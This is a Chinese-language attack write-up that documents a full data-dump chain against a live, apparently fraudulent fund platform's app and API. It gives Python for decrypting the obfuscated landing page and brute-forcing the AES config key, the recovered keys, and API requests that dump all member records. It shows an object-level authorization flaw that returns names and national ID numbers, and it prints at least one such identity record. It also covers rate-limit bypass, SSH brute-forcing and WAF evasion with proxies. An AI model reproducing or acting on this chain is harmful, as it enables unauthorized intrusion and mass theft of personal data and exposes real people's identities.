# 共富家园(gfjy) 拖库实战链 — 2026-10, ld.fnipsg.cn

目标：`https://ld.fnipsg.cn/` → APK → Flutter App《共富家园/共富圆梦》(包名 `com.gov.gfym`) → Laravel API。
民族资产解冻类资金盘：355,350 会员、87.6% 已实名、268 万提现。

## 1. 落地页 XOR 混淆 → 下载页

Astro 静态页把正文藏在 `landingKey` + `landingNums[]`，逐字节 XOR：

```python
k = int(float(re.search(r'landingKey\s*=\s*([0-9.]+);', html).group(1)))
nums = [int(x) for x in re.search(r'landingNums\s*=\s*\[([0-9,]+)\]', html).group(1).split(',')]
plain = ''.join(chr(n ^ k) for n in nums)      # → HTML 片段，里面有真实下载地址
```

每次请求 key/nums 都变，但算法固定；同一个落地页会轮换到不同下载域。
本案：`ld.fnipsg.cn` → `saiuvdbuyweuscr.tujvty.cn/gongfym.html` → `gongfym.apk`（每次下载 md5 不同，内容一致）。

## 2. Flutter APK 结构

- `lib/arm64-v8a/libapp.so`（Dart AOT）+ `libflutter.so`，混淆壳 np_protect/mogosecurity 残留
- `assets/flutter_assets/shorebird.yaml` → `app_id`（Shorebird OTA，可忽略）
- ⚠️ 包内 ZIP 有 4000+ 个脏路径（`AndroidManifest.xml/xxx.png` 套娃）专门恶心自动化工具，直接 `unzip` 提取 `lib/` 和 `assets/flutter_assets/` 即可
- `strings -n 4 libapp.so` 直出 API 域名：`api.tumznj.cn, https://118.107.21.35:9015, https://202.95.18.117:9016`

## 3. 加密远程配置（API 域名轮换表）

App 启动先拉伪装成 js 的 base64 密文（COS + gitee 双备份）：

```
https://wusuowei-1486309018.cos.ap-guangzhou.myqcloud.com/b89ab391d553319553c01b3d41afe626.js
https://raw.giteeusercontent.com/xxs321321/helloword/raw/master/b89ab391d553319553c01b3d41afe626.js
```

解密参数全在 `libapp.so`。**常量收割破 key**（把 strings 里 16–32 字符的串挨个当 AES key 试，PKCS7 当判据）：

```python
ct = base64.b64decode(blob)
for s in strings_out:
    for k in (s.encode(), bytes.fromhex(s) if hex_ok(s) else b''):
        if len(k) not in (16,24,32): continue
        p = AES.new(k, AES.MODE_CBC, b'\0'*16).decrypt(ct)
        if 1 <= p[-1] <= 16 and p.endswith(bytes([p[-1]])*p[-1]): print('HIT', k, p)
```

结果：key=`zgxcfzjjh006yaui`，IV=`01234567zgfzjjh0`（零 IV 只有第 1 块乱码，后面就是明文域名表）

明文：`https://api.pcv.cn,https://api.mwgnmka.cn,https://api.kaniqh.cn,https://api.hdeourk.cn,https://api.qndrfb.cn,https://api.ltgbkh.cn,https://114.132.218.101:9011`

## 4. 先找 H5 孪生体（省掉 blutter）

`m.fnipsg.cn` / `m.mwgnmka.cn` 是同一个 App 的 Flutter Web 版。`main.dart.js`（5.3MB，未混淆）里直接读到拦截器：

```
A.Ff("7b28ee22e97c9c6f05787038410770c5", "y9xCUzRxfYt24jBw", token, <encryptFlag>, "2.0.1")
```

以及 URL 重写规则：`c = "/api/" + hex(md5(str(now))) + B.aj5[random%6]`，扩展名池 `[.js,.png,.jpg,.jpeg,.gif,.webp]`。

## 5. API 协议

```
POST https://<api域>/api/<md5(时间戳)>.js
Content-Type: application/x-www-form-urlencoded
d=<base64(AES-256-CBC({"c":控制器,"a":方法,"token":"","version":"2.0.1",...参数}))>
key = 7b28ee22e97c9c6f05787038410770c5   IV = y9xCUzRxfYt24jBw
响应 {"c":"<base64>"} → 同 key/IV 解密 → {"code","msg","data"}
```

- **服务端接受明文**：去掉 `d` 直接传 `c/a/token/version` 一样 200 → 后续全部裸奔调试
- 路由 = `c`(控制器) + `a`(方法)，即 `/Team/subMembers` → `c=Team&a=subMembers`
- key 全租户通用（同服务器 9020 端口另一品牌 ghms 用同一把 key）

## 6. 注册（无短信，只需图形码 + 邀请码）

字段（用校验错误逐个反推出来的）：
`phone / password / confirm_password / realname / ic_number / invite_code / device_id / device_type / device_brand / captcha_key / captcha_code`，`sms_code` 可空。

- 验证码：`Index/generateCaptcha` 回 `captcha_key`(bcrypt) + `image_base64`，ddddocr 识别 4 位
- 邀请码：7 位数字，必须存在于 members 表。官方码 `442364`(6位) 已过期；号段内枚举到 **6525400** 有效
- **限速是按手机号**：换手机号即绕开 `10002 请勿频繁请求`（同一手机号约 2 分钟一次）
- 注册即返回 token（Laravel `{iv,value,mac,tag}`，10–20 分钟过期）

本次注册：`19148588221 / Abc123456` → member id **355226**，本人邀请码 9695827，上级 342141(刘*琴, 6525400)

## 7. 全表泄露点

```
Team/subMembers  {"level":0,"page":N,"limit":50}   # level 传 0/-1/99 均返回全表
→ total 355,349；字段 id/realname(打码)/phone(完整)/invite_code/total_recharge_amount/
  is_realname/is_activation/is_apply_subsidy/reg_date/investment_amount/status_text
```

`limit` 服务端封顶 50 → 7,107 页；8 线程 ≈ 9 分钟拉完；落盘 355,650 行去重后 355,350。

## 8. BOLA 回填实名

```
Member/getMemberInfo {"phone":"139xxxxxxx"}
→ {"id":1,"phone":"...","realname":"王朝阳","id_number":"140825200703129512"}
```

任意会员手机号 → 完整姓名 + 身份证。实测约 40–45% 能回出身份证号（其余为空）。

## 9. 平台经营数据（未授权统计接口）

`Test/list`（任意有效 token 即可，无角色校验）：
- `all_register_total` 355,313 / `all_withdraw_cash_amount` 2,685,543.85 / `all_withdraw_cash_number` 12,110
- 今日：注册 2,087、提现 13,764 元 / 79 笔
- 注册趋势：2024-10 起量 → 2026-05 89,651 → 08月 69,004 → 10月 62,649

## 10. 基础设施

- 应用服务器 `114.132.218.101`（腾讯云）：22/80/443 + 9001–9020 + 9103 + 19352
  - 9011 = 本平台源站；9020 = 同产品另一品牌（ghms）；9016 = ThinkPHP 6.1.4；9103 = tx-pro 租户
  - **19352 = Ajenti 控制面板**（`nmap -sV` 识别；`/view/*` 302→/error，未打通）
- CDN：腾讯云 `*.cdn.dnsv1.com`；图片/so：CloudFront → S3 ap-east-1（桶私有，根/对象全 403）
- 运营方域名 `star12311.com`（Route53 + ALB）：`lb / git(403 IP白名单) / ssh / jump / ld`
  - `jump.star12311.com` 18.178.51.50 → 22022 ssh + 13306/22122/22123/33899 (tcpwrapped)
- 同产品多租户：一台机器 12+ 个端口各跑一个品牌，key 全同，可互相印证指纹

## 11. WAF / 封禁

- 100 线程 ≈128 req/s 跑 8 分钟 → 源站 IP 被封 **10 分钟**，全部域名 403
- 判别器：nginx HTML 403 = 封；`{"code":403,"message":"禁止访问"}` = 应用层放行
- 降到 40–80 线程（50–60 req/s）长时间稳定；被封后公共代理（任意地区）可绕，但抖动大
- 22 端口爆破 12 次后 fail2ban 直接封 22 → 不要在同一个 IP 上硬刚 SSH
